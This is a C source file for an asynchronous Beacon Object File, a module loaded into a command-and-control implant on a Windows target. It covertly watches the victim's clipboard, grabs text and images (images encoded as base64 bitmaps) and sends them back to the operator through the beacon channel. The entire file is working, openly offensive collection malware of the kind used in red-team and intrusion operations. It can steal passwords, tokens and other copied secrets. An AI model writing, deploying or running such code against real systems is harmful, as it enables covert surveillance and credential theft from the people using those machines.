/*
    Name clipboard-monitor-bof
    Description: Async BOF to detect clipboard changes on a target system and return the clipboard contents.
    Author: Jakob Friedl/virtualloc
*/ 

#include <windows.h> 
#include "beacon.h"

VOID OutputClipboard(const wchar_t* pWide) {
    int utf8Len = WideCharToMultiByte(CP_UTF8, 0, pWide, -1, NULL, 0, NULL, NULL);
    char* utf8Buf = (char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, utf8Len + 2);
    if (!utf8Buf) return;

    WideCharToMultiByte(CP_UTF8, 0, pWide, -1, utf8Buf, utf8Len, NULL, NULL);
    utf8Buf[utf8Len - 1] = '\n';
    utf8Buf[utf8Len] = '\0';

    BeaconPrintf(CALLBACK_OUTPUT, "[+] Retrieved clipboard contents (%d bytes):\n\n", utf8Len);
    BeaconOutput(CALLBACK_OUTPUT, utf8Buf, utf8Len);
    HeapFree(GetProcessHeap(), 0, utf8Buf);
}

VOID CaptureClipboard(int monitor) {

    if (!OpenClipboard(NULL)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to open clipboard: %lu\n", GetLastError());
        return;
    }
    
    // Unicode
    if (IsClipboardFormatAvailable(CF_UNICODETEXT)){
        
        HANDLE hData = GetClipboardData(CF_UNICODETEXT);
        if (!hData){
            BeaconPrintf(CALLBACK_ERROR, "[-] Failed to retrieve clipboard data: %lu\n", GetLastError());
            CloseClipboard();
            return;
        }
        
        wchar_t* pWide = (wchar_t*)GlobalLock(hData);
        if (!pWide){
            BeaconPrintf(CALLBACK_ERROR, "[-] GlobalLock failed: %lu\n", GetLastError());
            CloseClipboard();
            return;
        }
        
        OutputClipboard(pWide); 
        GlobalUnlock(hData);
    }

    // ANSI
    else if (IsClipboardFormatAvailable(CF_TEXT)){
    
        HANDLE hData = GetClipboardData(CF_TEXT);
        if (!hData){
            BeaconPrintf(CALLBACK_ERROR, "[-] Failed to retrieve clipboard data: %lu\n", GetLastError());
            CloseClipboard();
            return;
        }
        
        char* pText = (char*)GlobalLock(hData);
        if (!pText){
            BeaconPrintf(CALLBACK_ERROR, "[-] GlobalLock failed: %lu\n", GetLastError());
            CloseClipboard();
            return;
        }

        // Convert ANSI to UTF-16 for extended characters
        int wLen = MultiByteToWideChar(CP_ACP, 0, pText, -1, NULL, 0);
        wchar_t* pWide = (wchar_t*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, wLen * sizeof(wchar_t));
        if (pWide) {
            MultiByteToWideChar(CP_ACP, 0, pText, -1, pWide, wLen);
            OutputClipboard(pWide); 
            HeapFree(GetProcessHeap(), 0, pWide);
        }

        GlobalUnlock(hData);
    }

    // Image, encoded as base64 BMP
    else if (IsClipboardFormatAvailable(CF_DIB)){
        
        // Capturing images does not work well with async execution, as the large amount of data blocks 
        // BeaconOutput and subsequently prevents BeaconWakeup from being called, resulting in the data 
        // to be sent back only on the next checkin.
        if (monitor){
            BeaconPrintf(CALLBACK_OUTPUT, "[-] Monitor mode does not support retrieval of images from the clipboard.\n"); 
            CloseClipboard(); 
            return; 
        }

        HANDLE hData = GetClipboardData(CF_DIB);
        if (!hData){
            BeaconPrintf(CALLBACK_ERROR, "[-] Failed to retrieve clipboard data: %lu\n", GetLastError());
            CloseClipboard();
            return;
        }

        SIZE_T dibSize = GlobalSize(hData);
        LPVOID pDib = GlobalLock(hData);
        if (!pDib){
            BeaconPrintf(CALLBACK_ERROR, "[-] GlobalLock failed: %lu\n", GetLastError());
            CloseClipboard();
            return;
        }
        
        BITMAPINFOHEADER* bih = (BITMAPINFOHEADER*)pDib;
        
        DWORD paletteSize = 0;
        if (bih->biBitCount <= 8)
            paletteSize = (bih->biClrUsed ? bih->biClrUsed : (1 << bih->biBitCount)) * sizeof(RGBQUAD);
            
        if (bih->biCompression == BI_BITFIELDS)
            paletteSize += 3 * sizeof(DWORD);
            
        if (bih->biSizeImage == 0)
        bih->biSizeImage = (DWORD)dibSize - sizeof(BITMAPINFOHEADER) - paletteSize;
        
        DWORD pixelOffset = sizeof(BITMAPFILEHEADER) + sizeof(BITMAPINFOHEADER) + paletteSize;
        SIZE_T totalSize  = sizeof(BITMAPFILEHEADER) + dibSize;

        BYTE* bmpBuf = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, totalSize);
        if (!bmpBuf){
            GlobalUnlock(hData);
            CloseClipboard();
            return;
        }

        BITMAPFILEHEADER* bfh = (BITMAPFILEHEADER*)bmpBuf;
        bfh->bfType    = 0x4D42;
        bfh->bfSize    = (DWORD)totalSize;
        bfh->bfOffBits = pixelOffset;

        RtlCopyMemory(bmpBuf + sizeof(BITMAPFILEHEADER), pDib, dibSize);
        GlobalUnlock(hData);

        static const char b64table[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        SIZE_T b64Len = ((totalSize + 2) / 3) * 4 + 2; 
        char* b64Buf = (char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, b64Len);
        if (b64Buf){
            SIZE_T i, j;
            for (i = 0, j = 0; i < totalSize;) {
                DWORD a = i < totalSize ? bmpBuf[i++] : 0;
                DWORD b = i < totalSize ? bmpBuf[i++] : 0;
                DWORD c = i < totalSize ? bmpBuf[i++] : 0;
                DWORD triple = (a << 16) | (b << 8) | c;
                b64Buf[j++] = b64table[(triple >> 18) & 0x3F];
                b64Buf[j++] = b64table[(triple >> 12) & 0x3F];
                b64Buf[j++] = b64table[(triple >>  6) & 0x3F];
                b64Buf[j++] = b64table[(triple      ) & 0x3F];
            }
            if (totalSize % 3 >= 1) b64Buf[j-1] = '=';
            if (totalSize % 3 == 1) b64Buf[j-2] = '=';
            b64Buf[j] = '\n';
            b64Buf[j + 1] = '\0';

            BeaconPrintf(CALLBACK_OUTPUT, "[+] Retrieved clipboard contents (%d bytes):\n", totalSize);
            BeaconPrintf(CALLBACK_OUTPUT, "[+] Decode image using: echo -n \"<base64>\" | base64 -d > clipboard.bmp\n\n");
            BeaconOutput(CALLBACK_OUTPUT, b64Buf, (int)(j + 1));
            HeapFree(GetProcessHeap(), 0, b64Buf);
        }

        HeapFree(GetProcessHeap(), 0, bmpBuf);
    }

    else {
        BeaconPrintf(CALLBACK_OUTPUT, "[-] Unsupported clipboard data type.\n"); 
    }

    CloseClipboard();
}

VOID go(char* args, int argc) {
    
    datap parser;
    HANDLE hStop = BeaconGetStopJobEvent();  
    
    BeaconDataParse(&parser, args, argc); 
    int monitor = BeaconDataInt(&parser); 
    int interval = BeaconDataInt(&parser); 
    
    DWORD status = {0}; 
    DWORD prev = {0}; 
    
    do {
        
        // Check if clipboard changed 
        DWORD curr = GetClipboardSequenceNumber();
        if (curr != prev) {
            prev = curr;  
            BeaconPrintf(CALLBACK_OUTPUT, "[+] Clipboard change detected.\n"); 
            CaptureClipboard(monitor); 

            if (!monitor)
                break; 

            BeaconWakeup(); 
        } 
        
        status = WaitForSingleObject(hStop, interval * 1000); 
        if (status == WAIT_OBJECT_0)  // Job cancelled 
            break; 
        if (status != WAIT_TIMEOUT)
            break;   

    } while (TRUE); 

    BeaconPrintf(CALLBACK_OUTPUT, "\n[+] BOF execution completed.\n"); 
    return; 
}

